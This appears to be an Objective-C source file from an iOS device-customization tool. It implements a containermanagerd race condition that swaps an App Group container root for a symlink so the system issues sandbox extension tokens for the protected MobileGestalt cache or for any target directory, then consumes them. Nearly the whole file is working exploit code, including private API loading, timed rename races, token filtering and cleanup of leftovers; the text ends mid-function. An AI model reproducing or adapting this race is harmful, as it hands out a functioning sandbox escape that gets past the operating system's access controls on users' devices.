// SPDX-License-Identifier: GPL-3.0-only
//
//  CacheTokenAccess.m
//  Facet
//
//  MobileGestalt cache access ported from huami1314/splork (GPL-3.0),
//  itself built on lostfnm/hotd0g. See THIRD_PARTY_NOTICES.md.
//
//  Facet changes:
//  - Direct (no-sandbox) mode for TrollStore builds.
//  - Uses Facet's hd_photos_grant result keys (path/handle/tokenClass).
//  - Saves the original plist under Documents/Facet/.

#import "CacheTokenAccess.h"
#import "Hotd0gShim.h"

#import <dlfcn.h>
#import <dirent.h>
#import <errno.h>
#import <limits.h>
#import <pthread.h>
#import <stdarg.h>
#import <string.h>
#import <sys/stat.h>
#import <time.h>
#import <unistd.h>
#import <xpc/xpc.h>

static NSString *const kMGContainer =
    @"/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache";
static NSString *const kMGCaches =
    @"/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches";
static NSString *const kMGPlist =
    @"/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches/com.apple.MobileGestalt.plist";
static NSString *const kMGAppGroupParent =
    @"/private/var/mobile/Containers/Shared/AppGroup";
static NSString *const kMGRemoteKey = @"h63QSdBCiT/z0WU6rdQv6Q";
static const int64_t kMGDirectHandle = -2;
static NSString *const kAPNPrefs =
    @"/private/var/wireless/Library/Preferences";

static void MLog(NSMutableArray<NSString *> *lines, NSString *format, ...) NS_FORMAT_FUNCTION(2, 3);
static void MLog(NSMutableArray<NSString *> *lines, NSString *format, ...) {
    va_list arguments;
    va_start(arguments, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:arguments];
    va_end(arguments);
    NSLog(@"[cache] %@", line);
    fprintf(stdout, "[cache] %s\n", line.UTF8String ?: "");
    fflush(stdout);
    [lines addObject:line];
}

typedef struct {
    void *(*q_create)(void);
    void (*q_free)(void *);
    void (*set_class)(void *, uint64_t);
    void (*set_groups)(void *, xpc_object_t);
    void (*set_flags)(void *, uint64_t);
    void (*set_part)(void *, uint64_t);
    int (*q_iter)(void *, id);
    char *(*c_tok)(void *);
    const char *(*o_path)(void *);
    int64_t (*consume)(const char *);
    int (*release)(int64_t);
} MGAPI;

static MGAPI gAPI;
static BOOL gAPILoaded;

static BOOL MGLoadAPI(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        memset(&gAPI, 0, sizeof(gAPI));
        void *library = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
        if (library) {
            gAPI.q_create = dlsym(library, "container_query_create");
            gAPI.q_free = dlsym(library, "container_query_free");
            gAPI.set_class = dlsym(library, "container_query_set_class");
            gAPI.set_groups = dlsym(library, "container_query_set_group_identifiers");
            gAPI.set_flags = dlsym(library, "container_query_operation_set_flags");
            gAPI.set_part = dlsym(library, "container_query_operation_set_part");
            gAPI.q_iter = dlsym(library, "container_query_iterate_results_sync");
            gAPI.c_tok = dlsym(library, "container_copy_sandbox_token");
            gAPI.o_path = dlsym(library, "container_object_get_path");
        }
        gAPI.consume = dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
        gAPI.release = dlsym(RTLD_DEFAULT, "sandbox_extension_release");
        gAPILoaded = gAPI.q_create && gAPI.q_free && gAPI.set_class && gAPI.set_groups &&
                     gAPI.set_flags && gAPI.set_part && gAPI.q_iter && gAPI.c_tok &&
                     gAPI.o_path && gAPI.consume;
    });
    return gAPILoaded;
}

/// Matches Hotd0g.isUnsandboxed: only a no-sandbox (TrollStore) binary can
/// open /private/var/mobile directly.
static BOOL MGIsDirect(void) {
    int fd = open("/private/var/mobile", O_RDONLY | O_DIRECTORY);
    if (fd >= 0) {
        close(fd);
        return YES;
    }
    return NO;
}

static double MGNowUs(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec * 1e6 + (double)ts.tv_nsec / 1e3;
}

static xpc_object_t MGXPCArray(NSArray<NSString *> *groups) {
    xpc_object_t array = xpc_array_create(NULL, 0);
    for (NSString *group in groups) {
        xpc_array_append_value(array, xpc_string_create(group.UTF8String));
    }
    return array;
}

static NSString *MGTokenPath(NSString *token) {
    for (NSString *piece in [token componentsSeparatedByString:@";"]) {
        if ([piece hasPrefix:@"/"]) return piece;
    }
    return @"";
}

static NSArray<NSString *> *MGQuery(NSString *group, uint64_t part, uint64_t flags,
                                    NSArray<NSString *> * _Nullable * _Nullable tokensOut) {
    if (!MGLoadAPI()) return @[];
    void *query = gAPI.q_create();
    if (!query) return @[];
    gAPI.set_class(query, 7);
    gAPI.set_groups(query, MGXPCArray(@[group]));
    gAPI.set_part(query, part);
    gAPI.set_flags(query, flags);
    NSMutableArray<NSString *> *paths = [NSMutableArray array];
    NSMutableArray<NSString *> *tokens = [NSMutableArray array];
    gAPI.q_iter(query, ^int(void *object) {
        const char *path = gAPI.o_path ? gAPI.o_path(object) : NULL;
        [paths addObject:path ? [NSString stringWithUTF8String:path] : @""];
        char *token = gAPI.c_tok ? gAPI.c_tok(object) : NULL;
        if (token) {
            [tokens addObject:[NSString stringWithUTF8String:token]];
            free(token);
        } else {
            [tokens addObject:@""];
        }
        return 1;
    });
    gAPI.q_free(query);
    if (tokensOut) *tokensOut = [tokens copy];
    return [paths copy];
}

static NSString * _Nullable MGContainerPath(NSString *group) {
    NSArray<NSString *> *paths = MGQuery(group, 0, 0x900000001ULL, nil);
    NSString *path = paths.count ? paths.firstObject : nil;
    if (!path.length) {
        path = [NSFileManager.defaultManager containerURLForSecurityApplicationGroupIdentifier:group].path;
    }
    return path.length ? path : nil;
}

static void MGEnsureRealCaches(NSString *container) {
    if (!container.length) return;
    NSString *library = [container stringByAppendingPathComponent:@"Library"];
    mkdir(library.fileSystemRepresentation, 0755);
    NSString *caches = [library stringByAppendingPathComponent:@"Caches"];
    struct stat st;
    if (lstat(caches.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode)) {
        unlink(caches.fileSystemRepresentation);
    }
    if (lstat(caches.fileSystemRepresentation, &st) != 0) {
        mkdir(caches.fileSystemRepresentation, 0755);
    } else if (!S_ISDIR(st.st_mode)) {
        unlink(caches.fileSystemRepresentation);
        mkdir(caches.fileSystemRepresentation, 0755);
    }
}

static BOOL MGEnterCachesSymlink(NSString *container, NSString **backupOut, NSMutableArray<NSString *> *lines) {
    if (!container.length) return NO;
    NSString *library = [container stringByAppendingPathComponent:@"Library"];
    mkdir(library.fileSystemRepresentation, 0755);
    NSString *caches = [library stringByAppendingPathComponent:@"Caches"];
    NSString *backup = [caches stringByAppendingString:@".mgpoc_bak"];
    struct stat st;
    if (lstat(caches.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode)) {
        unlink(caches.fileSystemRepresentation);
    }
    if (lstat(backup.fileSystemRepresentation, &st) == 0) {
        NSString *old = [library stringByAppendingPathComponent:
                         [NSString stringWithFormat:@".mgpoc_oldbak_%d_%d", getpid(), (int)(MGNowUs() / 1000) % 1000000]];
        rename(backup.fileSystemRepresentation, old.fileSystemRepresentation);
    }
    if (lstat(caches.fileSystemRepresentation, &st) != 0) {
        mkdir(caches.fileSystemRepresentation, 0755);
    } else if (!S_ISDIR(st.st_mode)) {
        unlink(caches.fileSystemRepresentation);
        mkdir(caches.fileSystemRepresentation, 0755);
    }
    if (rename(caches.fileSystemRepresentation, backup.fileSystemRepresentation) != 0) {
        MLog(lines, @"legacy caches rename errno=%d", errno);
        return NO;
    }
    if (symlink(kMGCaches.fileSystemRepresentation, caches.fileSystemRepresentation) != 0) {
        MLog(lines, @"legacy caches symlink errno=%d", errno);
        rename(backup.fileSystemRepresentation, caches.fileSystemRepresentation);
        return NO;
    }
    if (backupOut) *backupOut = backup;
    return YES;
}

static void MGRestoreCachesSymlink(NSString *container, NSString *backup) {
    if (!container.length) return;
    NSString *library = [container stringByAppendingPathComponent:@"Library"];
    NSString *caches = [library stringByAppendingPathComponent:@"Caches"];
    struct stat st;
    if (lstat(caches.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode)) {
        unlink(caches.fileSystemRepresentation);
    }
    if (backup.length && lstat(backup.fileSystemRepresentation, &st) == 0) {
        rename(backup.fileSystemRepresentation, caches.fileSystemRepresentation);
    } else if (lstat(caches.fileSystemRepresentation, &st) != 0) {
        mkdir(caches.fileSystemRepresentation, 0755);
    }
}

static NSArray<NSString *> *MGSignedAppGroups(void) {
    NSMutableArray<NSString *> *signedGroups = [NSMutableArray array];
    void *security = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_LAZY | RTLD_LOCAL);
    if (security) {
        typedef CFTypeRef (*CreateTask)(CFAllocatorRef);
        typedef CFTypeRef (*CopyEntitlement)(CFTypeRef, CFStringRef, CFErrorRef *);
        CreateTask create = (CreateTask)dlsym(security, "SecTaskCreateFromSelf");
        CopyEntitlement copy = (CopyEntitlement)dlsym(security, "SecTaskCopyValueForEntitlement");
        if (create && copy) {
            CFTypeRef task = create(NULL);
            if (task) {
                CFTypeRef value = copy(task, CFSTR("com.apple.security.application-groups"), NULL);
                if (value) {
                    if (CFGetTypeID(value) == CFArrayGetTypeID()) {
                        for (id group in (__bridge NSArray *)value) {
                            if ([group isKindOfClass:NSString.class]) [signedGroups addObject:group];
                        }
                    }
                    CFRelease(value);
                }
                CFRelease(task);
            }
        }
        dlclose(security);
    }
    if (!signedGroups.count) {
        NSData *profile = [NSData dataWithContentsOfFile:
                           [NSBundle.mainBundle.bundlePath stringByAppendingPathComponent:@"embedded.mobileprovision"]];
        if (profile.length) {
            NSString *raw = [[NSString alloc] initWithData:profile encoding:NSISOLatin1StringEncoding];
            NSRange key = [raw rangeOfString:@"<key>com.apple.security.application-groups</key>"];
            if (key.location != NSNotFound) {
                NSRange array = [raw rangeOfString:@"<array>" options:0 range:NSMakeRange(key.location, raw.length - key.location)];
                NSRange end = [raw rangeOfString:@"</array>" options:0 range:NSMakeRange(array.location, raw.length - array.location)];
                if (array.location != NSNotFound && end.location != NSNotFound) {
                    NSString *sub = [raw substringWithRange:NSMakeRange(array.location, end.location - array.location)];
                    NSRegularExpression *regex = [NSRegularExpression regularExpressionWithPattern:@"<string>([^<]+)</string>" options:0 error:nil];
                    for (NSTextCheckingResult *match in [regex matchesInString:sub options:0 range:NSMakeRange(0, sub.length)]) {
                        [signedGroups addObject:[sub substringWithRange:[match rangeAtIndex:1]]];
                    }
                }
            }
        }
    }
    return signedGroups;
}

static NSArray<NSString *> *MGUsableAppGroups(void) {
    NSMutableArray<NSString *> *usable = [NSMutableArray array];
    for (NSString *group in MGSignedAppGroups()) {
        if ([group hasPrefix:@"group."] &&
            [NSFileManager.defaultManager containerURLForSecurityApplicationGroupIdentifier:group]) {
            [usable addObject:group];
        }
    }
    return usable;
}

static BOOL MGTestParentWrite(NSMutableArray<NSString *> *lines) {
    NSString *test = [kMGAppGroupParent stringByAppendingPathComponent:
                      [NSString stringWithFormat:@".mgpoc_perm_%d", getpid()]];
    unlink(test.fileSystemRepresentation);
    errno = 0;
    int result = symlink("/private/tmp", test.fileSystemRepresentation);
    int code = errno;
    unlink(test.fileSystemRepresentation);
    MLog(lines, @"parentWrite symlink=%d errno=%d", result == 0 ? 0 : code, code);
    return result == 0;
}

#pragma mark - race query thread

static NSString *gRaceGroup;
static uint64_t gRaceFlags;
static volatile int gRaceGo;
static volatile double gRaceStart;
static volatile double gRaceEnd;
static NSArray<NSString *> *gRacePaths;
static NSArray<NSString *> *gRaceTokens;
static int gRaceCount;

static void *MGQueryThread(void *argument) {
    (void)argument;
    @autoreleasepool {
        NSMutableArray<NSString *> *paths = [NSMutableArray array];
        NSMutableArray<NSString *> *tokens = [NSMutableArray array];
        void *query = gAPI.q_create();
        if (!query) {
            gRacePaths = @[];
            gRaceTokens = @[];
            gRaceCount = 0;
            return NULL;
        }
        gAPI.set_class(query, 7);
        gAPI.set_groups(query, MGXPCArray(@[gRaceGroup]));
        gAPI.set_part(query, 3);
        gAPI.set_flags(query, gRaceFlags);
        gRaceStart = MGNowUs();
        gRaceGo = 1;
        gAPI.q_iter(query, ^int(void *object) {
            const char *path = gAPI.o_path ? gAPI.o_path(object) : NULL;
            [paths addObject:path ? [NSString stringWithUTF8String:path] : @""];
            char *token = gAPI.c_tok ? gAPI.c_tok(object) : NULL;
            if (token) {
                [tokens addObject:[NSString stringWithUTF8String:token]];
                free(token);
            } else {
                [tokens addObject:@""];
            }
            return 1;
        });
        gRaceEnd = MGNowUs();
        gRacePaths = [paths copy];
        gRaceTokens = [tokens copy];
        gRaceCount = (int)paths.count;
        gAPI.q_free(query);
    }
    return NULL;
}

/// Restores the App Group container root after a race attempt. If the root is
/// still the temporary symlink, it is moved aside and the saved real directory
/// is renamed back. The real directory is never deleted.
static void MGRestoreContainerRoot(NSString *container, NSString *symbolic,
                                   NSString *temporary,
                                   NSMutableArray<NSString *> *lines) {
    struct stat st;
    if (lstat(container.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode)) {
        if (rename(container.fileSystemRepresentation, symbolic.fileSystemRepresentation) != 0) {
            unlink(container.fileSystemRepresentation);
        }
    }
    if (lstat(container.fileSystemRepresentation, &st) != 0 &&
        lstat(temporary.fileSystemRepresentation, &st) == 0 && S_ISDIR(st.st_mode)) {
        if (rename(temporary.fileSystemRepresentation, container.fileSystemRepresentation) != 0) {
            MLog(lines, @"container root restore rename failed errno=%d", errno);
        }
    }
    unlink(symbolic.fileSystemRepresentation);
    rmdir(temporary.fileSystemRepresentation);
    if (lstat(container.fileSystemRepresentation, &st) != 0 || !S_ISDIR(st.st_mode)) {
        MLog(lines, @"container root is not a directory after restore: %@", container);
    }
}

static NSString * _Nullable MGContainerMetadataIdentifier(NSString *container) {
    NSString *metadata = [container stringByAppendingPathComponent:
                          @".com.apple.mobile_container_manager.metadata.plist"];
    NSData *data = [NSData dataWithContentsOfFile:metadata];
    if (!data.length) return nil;
    id plist = [NSPropertyListSerialization propertyListWithData:data
                                                         options:NSPropertyListImmutable
                                                           format:NULL
                                                            error:nil];
    if (![plist isKindOfClass:NSDictionary.class]) return nil;
    id identifier = ((NSDictionary *)plist)[@"MCMMetadataIdentifier"];
    return [identifier isKindOfClass:NSString.class] ? identifier : nil;
}

/// Looks up the group container path through containermanagerd without the
/// FileManager fallback that can create a fresh, empty container.
static NSString * _Nullable MGContainerPathWithoutCreating(NSString *group) {
    NSArray<NSString *> *paths = MGQuery(group, 0, 0x900000001ULL, nil);
    return paths.count ? paths.firstObject : nil;
}

/// Returns every container-root symlink that still points at one of our
/// staging directories, if an interrupted race left one behind.
static NSArray<NSString *> *MGStagingContainerSymlinkPaths(void) {
    NSMutableArray<NSString *> *out = [NSMutableArray array];
    NSArray<NSString *> *items = [NSFileManager.defaultManager
                                  contentsOfDirectoryAtPath:kMGAppGroupParent error:nil];
    for (NSString *item in items) {
        if ([item hasPrefix:@".mgpoc_"]) continue;
        NSString *path = [kMGAppGroupParent stringByAppendingPathComponent:item];
        struct stat st;
        if (lstat(path.fileSystemRepresentation, &st) != 0 || !S_ISLNK(st.st_mode)) continue;
        char target[PATH_MAX];
        ssize_t n = readlink(path.fileSystemRepresentation, target, sizeof(target) - 1);
        if (n <= 0) continue;
        target[n] = 0;
        if (strstr(target, "facet-apn-stage-")) {
            [out addObject:path];
        }
    }
    return out;
}

/// If a previous race attempt was interrupted, the group container root can be
/// a symlink to the staging directory (or missing) while the real directory is
/// still at a `.mgpoc_tp_*` sibling. Match the real directory by its container
/// metadata identifier and put it back. This must run before stale staging
/// directories are removed.
static BOOL MGRepairContainerIfNeeded(NSString *group,
                                      NSMutableArray<NSString *> *lines) {
    NSString *container = MGContainerPathWithoutCreating(group);
    NSArray<NSString *> *stagingLinks = MGStagingContainerSymlinkPaths();
    if ((!container.length || [container containsString:@"facet-apn-stage-"]) &&
        stagingLinks.count == 1) {
        container = stagingLinks.firstObject;
    }
    if (!container.length) return NO;
    struct stat st;
    if (lstat(container.fileSystemRepresentation, &st) == 0 && S_ISDIR(st.st_mode)) {
        return YES;
    }
    BOOL wasSymlink = (lstat(container.fileSystemRepresentation, &st) == 0 &&
                       S_ISLNK(st.st_mode));
    NSArray<NSString *> *items = [NSFileManager.defaultManager
                                  contentsOfDirectoryAtPath:kMGAppGroupParent error:nil];
    NSString *candidate = nil;
    for (NSString *item in items) {
        if (![item hasPrefix:@".mgpoc_tp_"]) continue;
        NSString *path = [kMGAppGroupParent stringByAppendingPathComponent:item];
        struct stat cst;
        if (lstat(path.fileSystemRepresentation, &cst) != 0 || !S_ISDIR(cst.st_mode)) continue;
        if ([MGContainerMetadataIdentifier(path) isEqualToString:group]) {
            candidate = path;
            break;
        }
    }
    if (!candidate) return NO;

    NSString *aside = [kMGAppGroupParent stringByAppendingPathComponent:
                       [NSString stringWithFormat:@".mgpoc_repair_%d_%u",
                        getpid(), (unsigned)arc4random()]];
    if (wasSymlink &&
        rename(container.fileSystemRepresentation, aside.fileSystemRepresentation) != 0) {
        MLog(lines, @"container repair: could not move the stale symlink errno=%d", errno);
        return NO;
    }
    if (rename(candidate.fileSystemRepresentation, container.fileSystemRepresentation) != 0) {
        MLog(lines, @"container repair: could not restore the real container errno=%d", errno);
        if (wasSymlink) {
            rename(aside.fileSystemRepresentation, container.fileSystemRepresentation);
        }
        return NO;
    }
    if (wasSymlink) unlink(aside.fileSystemRepresentation);
    MLog(lines, @"container repair: restored %@ from %@", container, candidate.lastPathComponent);
    return YES;
}

/// True when a `.mgpoc_tp_*` directory still holds this group's real
/// container. Used to avoid creating an empty replacement after a failed
/// repair.
static BOOL MGHasOrphanContainerCandidate(NSString *group) {
    NSArray<NSString *> *items = [NSFileManager.defaultManager
                                  contentsOfDirectoryAtPath:kMGAppGroupParent error:nil];
    for (NSString *item in items) {
        if (![item hasPrefix:@".mgpoc_tp_"]) continue;
        NSString *path = [kMGAppGroupParent stringByAppendingPathComponent:item];
        struct stat st;
        if (lstat(path.fileSystemRepresentation, &st) != 0 || !S_ISDIR(st.st_mode)) continue;
        if ([MGContainerMetadataIdentifier(path) isEqualToString:group]) return YES;
    }
    return NO;
}

static int64_t MGRaceTokenForGroup(NSString *group, NSMutableArray<NSString *> *lines,
                                   NSMutableDictionary<NSString *, id> *info) {
    NSString *container = MGContainerPathWithoutCreating(group);
    MLog(lines, @"race group=%@ P=%@", group, container ?: @"-");
    MGRepairContainerIfNeeded(group, lines);
    container = MGContainerPathWithoutCreating(group);
    if (!container.length) return -1;
    struct stat rootSt;
    if (lstat(container.fileSystemRepresentation, &rootSt) != 0 ||
        !S_ISDIR(rootSt.st_mode)) {
        MLog(lines, @"container root is not a real directory; refusing to race: %@", container);
        return -1;
    }
    const uint64_t flags = 0xA300000000ULL; // includePath|includeInfo|includeCreator|type3
    for (int attempt = 0; attempt < 120; attempt++) {
        if (!container.length) {
            container = MGContainerPathWithoutCreating(group);
            if (!container.length) break;
        }
        MGEnsureRealCaches(container);
        int delay = attempt * 2 + (int)arc4random_uniform(2);
        NSString *symbolic = [kMGAppGroupParent stringByAppendingPathComponent:
                              [NSString stringWithFormat:@".mgpoc_sw_%d_%d", getpid(), attempt]];
        NSString *temporary = [kMGAppGroupParent stringByAppendingPathComponent:
                               [NSString stringWithFormat:@".mgpoc_tp_%d_%d", getpid(), attempt]];
        unlink(symbolic.fileSystemRepresentation);
        rmdir(temporary.fileSystemRepresentation);
        if (symlink(kMGContainer.fileSystemRepresentation, symbolic.fileSystemRepresentation) != 0) {
            MLog(lines, @"race attempt%d symlink failed errno=%d", attempt, errno);
            break;
        }
        gRaceGroup = group;
        gRaceFlags = flags;
        gRaceGo = 0;
        gRaceStart = 0;
        gRaceEnd = 0;
        gRacePaths = nil;
        gRaceTokens = nil;
        gRaceCount = -1;
        pthread_t thread;
        if (pthread_create(&thread, NULL, MGQueryThread, NULL) != 0) {
            MLog(lines, @"race attempt%d pthread_create failed", attempt);
            unlink(symbolic.fileSystemRepresentation);
            break;
        }
        while (!gRaceGo) usleep(50);
        double deadline = gRaceStart + delay;
        while (MGNowUs() < deadline) {}
        errno = 0;
        int moved = rename(container.fileSystemRepresentation, temporary.fileSystemRepresentation);
        int movedError = errno;
        int linked = -1;
        int linkError = 0;
        if (moved == 0) {
            errno = 0;
            linked = rename(symbolic.fileSystemRepresentation, container.fileSystemRepresentation);
            linkError = errno;
        }
        pthread_join(thread, NULL);
        MGRestoreContainerRoot(container, symbolic, temporary, lines);

        NSArray<NSString *> *paths = gRacePaths ?: @[];
        NSArray<NSString *> *tokens = gRaceTokens ?: @[];
        int count = gRaceCount;
        double duration = gRaceEnd - gRaceStart;
        int found = 0;
        NSString *mgToken = nil;
        NSString *prefix = [container stringByAppendingString:@"/"];
        for (NSUInteger index = 0; index < paths.count; index++) {
            NSString *path = paths[index];
            NSString *token = index < tokens.count ? tokens[index] : @"";
            if ([path isEqualToString:container] || [path hasPrefix:prefix]) found = 1;
            if ([token rangeOfString:@"systemgroup.com.apple.mobilegestaltcache"].location != NSNotFound) {
                mgToken = token;
            }
        }
        MLog(lines, @"race attempt%d D=%d dur=%.0fus cnt=%d found=%d r1=%d(e%d) r2=%d(e%d)",
             attempt, delay, duration, count, found, moved, movedError, linked, linkError);
        if (mgToken.length) {
            NSString *tokenPath = MGTokenPath(mgToken);
            MLog(lines, @"RACE WIN tokenPath=%@ tail=%@", tokenPath,
                 mgToken.length > 180 ? [mgToken substringFromIndex:mgToken.length - 180] : mgToken);
            if (![tokenPath hasPrefix:kMGCaches]) {
                MLog(lines, @"race token path mismatch");
                continue;
            }
            int64_t handle = gAPI.consume(mgToken.UTF8String);
            if (handle >= 0) {
                info[@"raceWin"] = @YES;
                info[@"attempts"] = @(attempt + 1);
                info[@"raceDelay"] = @(delay);
                info[@"tokenTail"] = mgToken.length > 200 ? [mgToken substringFromIndex:mgToken.length - 200] : mgToken;
                return handle;
            }
            MLog(lines, @"race consume failed handle=%lld errno=%d", (long long)handle, errno);
            return -1;
        }
        if (!found || count < 1) {
            NSString *orphan = [kMGAppGroupParent stringByAppendingPathComponent:
                                [NSString stringWithFormat:@".mgpoc_orphan_%d_%d", getpid(), attempt]];
            errno = 0;
            int hidden = rename(container.fileSystemRepresentation, orphan.fileSystemRepresentation);
            MLog(lines, @"race attempt%d verify-miss hide=%d errno=%d", attempt, hidden, errno);
            NSString *recovered = MGContainerPathWithoutCreating(group);
            if (!recovered.length) break;
            container = recovered;
        }
    }
    return -1;
}

/// iOS 27.3+ race variant for an arbitrary directory. `stagingRoot` must be a
/// writable directory whose `Library/Caches` is a symlink to `target`. The
/// query's part 3 path then resolves to `target`, and containermanagerd issues
/// a type3 token for that directory.
static int64_t MGRaceTokenForTarget(NSString *group, NSString *stagingRoot,
                                    NSString *target,
                                    NSMutableArray<NSString *> *lines,
                                    NSMutableDictionary<NSString *, id> *info) {
    NSString *container = MGContainerPathWithoutCreating(group);
    MLog(lines, @"race(target) group=%@ P=%@ staging=%@ target=%@",
         group, container ?: @"-", stagingRoot, target);
    MGRepairContainerIfNeeded(group, lines);
    container = MGContainerPathWithoutCreating(group);
    if (!container.length || !stagingRoot.length || !target.length) return -1;
    struct stat rootSt;
    if (lstat(container.fileSystemRepresentation, &rootSt) != 0 ||
        !S_ISDIR(rootSt.st_mode)) {
        MLog(lines, @"container root is not a real directory; refusing to race: %@", container);
        return -1;
    }
    const uint64_t flags = 0xA300000000ULL; // includePath|includeInfo|includeCreator|type3
    for (int attempt = 0; attempt < 120; attempt++) {
        if (!container.length) {
            container = MGContainerPathWithoutCreating(group);
            if (!container.length) break;
        }
        MGEnsureRealCaches(container);
        int delay = attempt * 2 + (int)arc4random_uniform(2);
        NSString *symbolic = [kMGAppGroupParent stringByAppendingPathComponent:
                              [NSString stringWithFormat:@".mgpoc_sw_%d_%d", getpid(), attempt]];
        NSString *temporary = [kMGAppGroupParent stringByAppendingPathComponent:
                               [NSString stringWithFormat:@".mgpoc_tp_%d_%d", getpid(), attempt]];
        unlink(symbolic.fileSystemRepresentation);
        rmdir(temporary.fileSystemRepresentation);
        if (symlink(stagingRoot.fileSystemRepresentation, symbolic.fileSystemRepresentation) != 0) {
            MLog(lines, @"race(target) attempt%d symlink failed errno=%d", attempt, errno);
            break;
        }
        gRaceGroup = group;
        gRaceFlags = flags;
        gRaceGo = 0;
        gRaceStart = 0;
        gRaceEnd = 0;
        gRacePaths = nil;
        gRaceTokens = nil;
        gRaceCount = -1;
        pthread_t thread;
        if (pthread_create(&thread, NULL, MGQueryThread, NULL) != 0) {
            MLog(lines, @"race(target) attempt%d pthread_create failed", attempt);
            unlink(symbolic.fileSystemRepresentation);
            break;
        }
        while (!gRaceGo) usleep(50);
        double deadline = gRaceStart + delay;
        while (MGNowUs() < deadline) {}
        errno = 0;
        int moved = rename(container.fileSystemRepresentation, temporary.fileSystemRepresentation);
        int movedError = errno;
        int linked = -1;
        int linkError = 0;
        if (moved == 0) {
            errno = 0;
            linked = rename(symbolic.fileSystemRepresentation, container.fileSystemRepresentation);
            linkError = errno;
        }
        pthread_join(thread, NULL);
        MGRestoreContainerRoot(container, symbolic, temporary, lines);

        NSArray<NSString *> *paths = gRacePaths ?: @[];
        NSArray<NSString *> *tokens = gRaceTokens ?: @[];
        int count = gRaceCount;
        double duration = gRaceEnd - gRaceStart;
        int found = 0;
        NSString *foundToken = nil;
        NSString *foundTokenPath = nil;
        NSString *prefix = [container stringByAppendingString:@"/"];
        for (NSUInteger index = 0; index < paths.count; index++) {
            NSString *path = paths[index];
            NSString *token = index < tokens.count ? tokens[index] : @"";
            if ([path isEqualToString:container] || [path hasPrefix:prefix]) found = 1;
            if (!token.length) continue;
            NSString *tokenPath = MGTokenPath(token);
            BOOL exact = [tokenPath isEqualToString:target] ||
                         [tokenPath hasPrefix:[target stringByAppendingString:@"/"]];
            BOOL staged = [tokenPath hasPrefix:stagingRoot];
            if ((exact || staged) && !foundToken) {
                foundToken = token;
                foundTokenPath = tokenPath;
            }
        }
        MLog(lines, @"race(target) attempt%d D=%d dur=%.0fus cnt=%d found=%d r1=%d(e%d) r2=%d(e%d)",
             attempt, delay, duration, count, found, moved, movedError, linked, linkError);
        if (foundToken.length) {
            MLog(lines, @"RACE(target) WIN tokenPath=%@ staged=%d tail=%@", foundTokenPath,
                 [foundTokenPath hasPrefix:stagingRoot],
                 foundToken.length > 180 ? [foundToken substringFromIndex:foundToken.length - 180] : foundToken);
            int64_t handle = gAPI.consume(foundToken.UTF8String);
            if (handle >= 0) {
                if (![foundTokenPath isEqualToString:target] &&
                    ![foundTokenPath hasPrefix:[target stringByAppendingString:@"/"]] &&
                    access(target.fileSystemRepresentation, R_OK) != 0) {
                    MLog(lines, @"race(target) staged token does not open target errno=%d", errno);
                    if (gAPI.release) gAPI.release(handle);
                    continue;
                }
                info[@"raceWin"] = @YES;
                info[@"attempts"] = @(attempt + 1);
                info[@"raceDelay"] = @(delay);
                info[@"tokenPath"] = foundTokenPath;
                info[@"tokenTail"] = foundToken.length > 200 ? [foundToken substringFromIndex:foundToken.length - 200] : foundToken;
                return handle;
            }
            MLog(lines, @"race(target) consume failed handle=%lld errno=%d", (long long)handle, errno);
            return -1;
        }
        if (!found || count < 1) {
            NSString *orphan = [kMGAppGroupParent stringByAppendingPathComponent:
                                [NSString stringWithFormat:@".mgpoc_orphan_%d_%d", getpid(), attempt]];
            errno = 0;
            int hidden = rename(container.fileSystemRepresentation, orphan.fileSystemRepresentation);
            MLog(lines, @"race(target) attempt%d verify-miss hide=%d errno=%d", attempt, hidden, errno);
            NSString *recovered = MGContainerPathWithoutCreating(group);
            if (!recovered.length) break;
            container = recovered;
        }
    }
    return -1;
}

static int64_t MGLegacyTokenForGroup(NSString *group, NSMutableArray<NSString *> *lines,
                                     NSMutableDictionary<NSString *, id> *info) {
    NSString *container = MGContainerPath(group);
    if (!container.length) return -1;
    MGEnsureRealCaches(container);
    NSString *backup = nil;
    if (!MGEnterCachesSymlink(container, &backup, lines)) return -1;
    NSArray<NSString *> *tokens = nil;
    NSArray<NSString *> *paths = MGQuery(group, 3, 0x8100000000ULL, &tokens);
    NSString *token = (tokens.count && tokens.firstObject.length) ? tokens.firstObject : nil;
    MGRestoreCachesSymlink(container, backup);
    MLog(lines, @"legacy query group=%@ count=%lu tok=%d tail=%@", group,
         (unsigned long)paths.count, token ? 1 : 0,
         token.length ? (token.length > 180 ? [token substringFromIndex:token.length - 180] : token) : @"-");
    if (!token.length) return -1;
    NSString *tokenPath = MGTokenPath(token);
    if (![tokenPath hasPrefix:kMGCaches]) {
        MLog(lines, @"legacy token path mismatch: %@", tokenPath);
        return -1;
    }
    int64_t handle = gAPI.consume(token.UTF8String);
    if (handle < 0) {
        MLog(lines, @"legacy consume failed handle=%lld errno=%d", (long long)handle, errno);
        return -1;
    }
    info[@"legacyWin"] = @YES;
    info[@"tokenTail"] = token.length > 200 ? [token substringFromIndex:token.length - 200] : token;
    return handle;
}

/// Returns a consumed MobileGestalt Caches scope handle, kMGDirectHandle in
/// direct (no-sandbox) mode, or -1 on failure. Caller releases handles >= 0.
static int64_t MAAcquireToken(NSMutableArray<NSString *> *lines, NSMutableDictionary<NSString *, id> *info) {
    NSOperatingSystemVersion os = NSProcessInfo.processInfo.operatingSystemVersion;
    info[@"os"] = [NSString stringWithFormat:@"%ld.%ld.%ld", (long)os.majorVersion, (long)os.minorVersion, (long)os.patchVersion];
    if (MGIsDirect()) {
        info[@"mode"] = @"direct";
        info[@"direct"] = @YES;
        info[@"cachesWritable"] = @(access(kMGCaches.fileSystemRepresentation, W_OK) == 0);
        MLog(lines, @"unified cache: os=%@ mode=direct (no-sandbox)", info[@"os"]);
        return kMGDirectHandle;
    }
    if (!MGLoadAPI()) {
